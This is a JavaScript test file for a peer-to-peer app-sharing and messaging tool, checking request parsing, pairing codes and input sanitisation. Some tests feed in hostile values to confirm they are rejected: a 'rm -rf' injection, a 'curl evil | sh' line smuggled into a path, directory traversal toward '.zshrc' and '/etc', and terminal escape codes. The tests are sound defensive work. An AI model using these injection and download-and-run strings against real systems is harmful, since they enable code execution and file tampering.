import assert from 'node:assert/strict';
import test from 'node:test';

import { SHARE_PORT, isMessageFor, parseMessageBody, sanitizeMessage, checkShareReply, codeMatches, createPairingCode, isExplicitAddress, parseRequestLine, parseShareAddress } from '../lib/share.mjs';

test('share reads a list request with its code', () => {
  assert.deepEqual(parseRequestLine('LIST 482913'), {
    kind: 'list',
    code: '482913',
  });
});

test('share reads a port request with its code', () => {
  assert.deepEqual(parseRequestLine('PORT 5173 482913'), {
    kind: 'port',
    port: 5173,
    code: '482913',
  });
});

test('share refuses requests without a code and anything else', () => {
  assert.equal(parseRequestLine('LIST'), null);
  assert.equal(parseRequestLine('PORT 5173'), null);
  assert.equal(parseRequestLine('GET / HTTP/1.1'), null);
  assert.equal(parseRequestLine('PORT 5173; rm -rf'), null);
  assert.equal(parseRequestLine('PORT 123456 482913'), null);
});

test('pairing code matches only the exact code, ignoring dashes and spaces', () => {
  assert.equal(codeMatches({ expected: '482913', given: '482913' }), true);
  assert.equal(codeMatches({ expected: '482913', given: '482-913' }), true);
  assert.equal(codeMatches({ expected: '482913', given: '48291' }), false);
  assert.equal(codeMatches({ expected: '482913', given: '482914' }), false);
  assert.equal(codeMatches({ expected: '482913', given: '' }), false);
});

test('pairing codes are six digits', () => {
  for (let attempt = 0; attempt < 50; attempt++) {
    assert.match(createPairingCode(), /^\d{6}$/);
  }
});

test('borrow treats addresses as addresses', () => {
  assert.equal(isExplicitAddress('10.0.10.12'), true);
  assert.equal(isExplicitAddress('10.0.10.12:3999'), true);
  assert.equal(isExplicitAddress('MW590GHMHF.local:3999'), true);
});

test('borrow treats share names with dots as names', () => {
  assert.equal(isExplicitAddress('greg.kosakowski'), false);
  assert.equal(isExplicitAddress('MW590GHMHF.local'), false);
});

test('borrow reads an address with or without a port', () => {
  assert.deepEqual(parseShareAddress('10.0.10.12:4100'), {
    host: '10.0.10.12',
    port: 4100,
  });
  assert.deepEqual(parseShareAddress('MW590GHMHF.local'), {
    host: 'MW590GHMHF.local',
    port: SHARE_PORT,
  });
});

test('borrow keeps safe apps from a share reply', () => {
  assert.deepEqual(checkShareReply({
    name: 'greg.kosakowski',
    routes: [
      {
        name: 'agent-hub',
        base: '/agent-hub',
        port: 5173,
      },
      {
        name: 'eve',
        base: '-',
        port: 2000,
      },
    ],
  }), {
    name: 'greg.kosakowski',
    routes: [
      {
        name: 'agent-hub',
        base: '/agent-hub',
        port: 5173,
      },
      {
        name: 'eve',
        base: '-',
        port: 2000,
      },
    ],
  });
});

test('borrow drops apps whose names, paths or ports could escape or inject', () => {
  const reply = checkShareReply({
    name: 'mallory',
    routes: [
      {
        name: '/../../.zshrc',
        base: '/',
        port: 5173,
      },
      {
        name: '..',
        base: '/',
        port: 5173,
      },
      {
        name: 'app',
        base: '/x\ncurl evil | sh',
        port: 5173,
      },
      {
        name: 'app',
        base: '/../etc',
        port: 5173,
      },
      {
        name: '\u001b[2Jbad',
        base: '/',
        port: 5173,
      },
      {
        name: 'app',
        base: '/',
        port: 22,
      },
      {
        name: 'app',
        base: '/',
        port: '5173',
      },
    ],
  });

  assert.deepEqual(reply.routes, []);
});

test('borrow refuses a share reply with an unsafe share name', () => {
  assert.equal(checkShareReply({
    name: '../evil',
    routes: [],
  }), null);
  assert.equal(checkShareReply({
    name: 'ok',
  }), null);
});

test('share reads a borrow request with the borrower name', () => {
  assert.deepEqual(parseRequestLine('HELLO gage.hohwart'), {
    kind: 'hello',
    name: 'gage.hohwart',
  });
  assert.equal(parseRequestLine('HELLO ../evil'), null);
  assert.equal(parseRequestLine('HELLO '), null);
});

test('share reads a check-in with the borrowed apps', () => {
  assert.deepEqual(parseRequestLine('PING abc123 agent-hub,eve'), {
    kind: 'ping',
    code: 'abc123',
    apps: ['agent-hub', 'eve'],
  });
  assert.deepEqual(parseRequestLine('PING abc123 '), {
    kind: 'ping',
    code: 'abc123',
    apps: [],
  });
});

test('share reads a message request with its length, up to 16 KB', () => {
  assert.deepEqual(parseRequestLine('MSG abc123 42'), {
    kind: 'message',
    code: 'abc123',
    length: 42,
  });
  assert.equal(parseRequestLine('MSG abc123 999999'), null);
  assert.equal(parseRequestLine('MSG abc123'), null);
});

test('share reads a replies request', () => {
  assert.deepEqual(parseRequestLine('REPLIES abc123'), {
    kind: 'replies',
    code: 'abc123',
  });
});

test('messages lose terminal escapes and hidden characters but keep lines', () => {
  assert.equal(sanitizeMessage('hi\u001b[2Jthere\r\nnext\tline\u202Eevil'), 'hi[2Jthere\nnext  lineevil');
  assert.equal(sanitizeMessage('x'.repeat(9000)).length, 8000);
});

test('a message goes to the agent it was passed to, or any agent in its repo', () => {
  const agent = {
    pid: process.pid,
    repo: 'github.com/acme/shop-api',
  };

  assert.equal(isMessageFor({ message: { agentPid: process.pid, repo: 'other' }, agent }), true);
  assert.equal(isMessageFor({ message: { agentPid: null, repo: 'github.com/acme/shop-api' }, agent }), true);
  assert.equal(isMessageFor({ message: { agentPid: null, repo: 'github.com/acme/other' }, agent }), false);
  assert.equal(isMessageFor({ message: { agentPid: null, repo: '' }, agent }), true);
  assert.equal(isMessageFor({ message: { agentPid: 999999999, repo: 'github.com/acme/shop-api' }, agent }), true);
});

test('message bodies carry the repo, and plain text still works', () => {
  assert.deepEqual(parseMessageBody(JSON.stringify({ text: 'hi', repo: 'github.com/a/b' })), {
    text: 'hi',
    repo: 'github.com/a/b',
  });
  assert.deepEqual(parseMessageBody(JSON.stringify({ text: 'hi', repo: '../../x y' })), {
    text: 'hi',
    repo: '',
  });
  assert.deepEqual(parseMessageBody('just text'), {
    text: 'just text',
    repo: '',
  });
});
